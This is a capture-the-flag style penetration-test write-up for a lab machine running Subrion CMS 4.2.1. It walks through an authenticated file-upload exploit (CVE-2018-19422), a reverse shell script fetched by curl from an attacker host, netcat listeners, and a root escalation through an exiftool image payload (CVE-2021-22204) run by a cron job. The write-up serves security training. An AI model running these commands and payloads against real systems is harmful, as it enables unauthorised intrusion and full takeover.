# Exfiltrated

## 1. Machine Information
- **Target IP:** `192.168.x.163`
- **OS:** Linux
- **Difficulty:** Intermediate
- **Attack Summary:** Exploiting an arbitrary file upload vulnerability in **Subrion CMS 4.2.1** (`CVE-2018-19422`, `EDB-ID: 49876`) via the admin panel allowed executing a reverse shell payload as `www-data`, with local enumeration via `linpeas.sh` identifying a root cron job running `/opt/image-exif.sh`.
---

## 2. Initial Access

- **Vulnerability Explanation:** Subrion CMS 4.2.1 is vulnerable to an authenticated arbitrary file upload / file upload bypass leading to remote code execution (`CVE-2018-19422`, `EDB-ID: 49876`), allowing an attacker with admin access to upload and execute a payload on the web server as `www-data`.
- **Vulnerability Fix:** Upgrade Subrion CMS to a version that patches `CVE-2018-19422`, enforce strict file type/extension validation on uploaded files, disable execution of scripts inside upload directories, and restrict administrative panel access.
- **Severity:** Critical
- **Steps to reproduce the attack:** Added `192.168.206.163 exfiltrated.offsec` to `/etc/hosts`, accessed the Subrion CMS site and admin panel (`/panel`), located `49876.py` (`CVE-2018-19422`) via `searchsploit`, hosted `reverseshell.sh` over HTTP, started a Netcat listener on port `80`, and used `49876.py` to upload a webshell and execute `reverseshell.sh` to gain a shell as `www-data`.

## 3. Service Enumeration

| IP Address | Ports Open |
| :--- | :--- |
| `192.168.x.163` | TCP: 22, 80 |

```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.163 -oN nmap-192.168.x.163.txt
```
```text
# Nmap 7.99 scan initiated Tue Oct 20 02:58:57 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.163.txt 192.168.206.163
Nmap scan report for exfiltrated.offsec (192.168.206.163)
Host is up (0.043s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 c1:99:4b:95:22:25:ed:0f:85:20:d3:63:b4:48:bb:cf (RSA)
|   256 0f:44:8b:ad:ad:95:b8:22:6a:f0:36:ac:19:d0:0e:f3 (ECDSA)
|_  256 32:e1:2a:6c:cc:7c:e6:3e:23:f4:80:8d:33:ce:9b:3a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 7 disallowed entries 
| /backup/ /cron/? /front/ /install/ /panel/ /tmp/ 
|_/updates/
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Home :: Powered by Subrion 4.2
Device type: general purpose|router
Running: Linux 5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 4 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT      ADDRESS
1   42.54 ms 192.168.45.1
2   42.41 ms 192.168.45.254
3   42.59 ms 192.168.251.1
4   42.69 ms exfiltrated.offsec (192.168.206.163)

OS and Service detection performed. Please report any incorrect results at [https://nmap.org/submit/](https://nmap.org/submit/) .
# Nmap done at Tue Oct 20 02:59:39 2026 -- 1 IP address (1 host up) scanned in 42.51 seconds
```

Map `exfiltrated.offsec` to the target IP in `/etc/hosts` to browse the Subrion CMS application and admin panel (`/panel`):

```bash
echo "192.168.x.163 exfiltrated.offsec" | sudo tee -a /etc/hosts
cat /etc/hosts
```


## 4. Initial Access - Subrion CMS RCE

Access the web application and log in to the admin panel (`/panel`) using the credentials `admin:admin`:
![Subrion CMS web application](./assets/1-subrion-web.png)

The dashboard shows Subrion CMS version `4.2.1` is running:
![Subrion CMS 4.2.1 admin dashboard](./assets/2-subrion-panel.png)

Searching with `searchsploit` for `Subrion CMS 4.2.1` reveals an arbitrary file upload exploit (`php/webapps/49876.py`, `CVE-2018-19422`):

```bash
searchsploit Subrion CMS 4.2.1
searchsploit -m php/webapps/49876.py
```
![Searchsploit Subrion CMS 4.2.1 results](./assets/3-searchsploit.png)

Host `reverseshell.sh` via a Python HTTP server, start a Netcat listener on port `80`, and run `49876.py` to upload the webshell and trigger the reverse shell on the target:

```bash
python3 -m http.server 8000
```
```bash
rlwrap nc -lvnp 80
```
```bash
python3 49876.py -u 'http://exfiltrated.offsec/panel/' -l admin -p admin
$ curl -0 http://<Attacker-IP>:8000/reverseshell.sh
$ chmod +x reverseshell.sh
$ bash reverseshell.sh
```
![Exploit execution and webshell upload](./assets/4-subrion-exploit.png)

Successfully established a connection to the target machine:
![Connection established to target](./assets/5-target-connection.png)

---

## 5. Privilege Escalation

Download and prepare `linpeas.sh` on the target machine to enumerate local privilege escalation vectors:

```bash
curl -O http://<Attacker-IP>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

Running `linpeas.sh` reveals scheduled cron jobs, including a `root` cron job executing `/opt/image-exif.sh` every minute (`* * * * * root bash /opt/image-exif.sh`):

![Cron jobs found via linpeas](./assets/6-linpeas-cron.png)

Inspecting `/opt/image-exif.sh` shows that root periodically iterates over *.jpg files inside `/var/www/html/subrion/uploads` and runs `exiftool` on each image file:
```bash
cat /opt/image-exif.sh
exiftool -ver
```
![image-exif](./assets/7-image-exif.png)

The target system runs exiftool version 11.88, which is affected by CVE-2021-22204:
```bash
searchsploit exiftool 11
searchsploit -m linux/local/50911.py
```
![searchsploit](./assets/8-searchsploit.png)

Generating a reverse shell payload image and opening listener:
```bash
python3 50911.py -s <Attacker-IP> <Port>
```
```bash
rlwrap nc -lvnp <Port>
```
![payload](./assets/9-payload.png)


From the www-data shell in `/var/www/html/subrion/uploads`, download image.jpg from the attacker machine:
```bash
curl -O http://<Attacker-IP>:8000/image.jpg
```
![upload-payload](./assets/10-upload-payload.png)

The payload executes as root and connects back to attcker:
![root-shell](./assets/11-root-shell.png)

---

## 6. Post-Exploitation

Proof.txt value:
```bash
cat /root/proof.txt && whoami && hostname && ip addr show
```
![proof](./assets/12-proof.png)
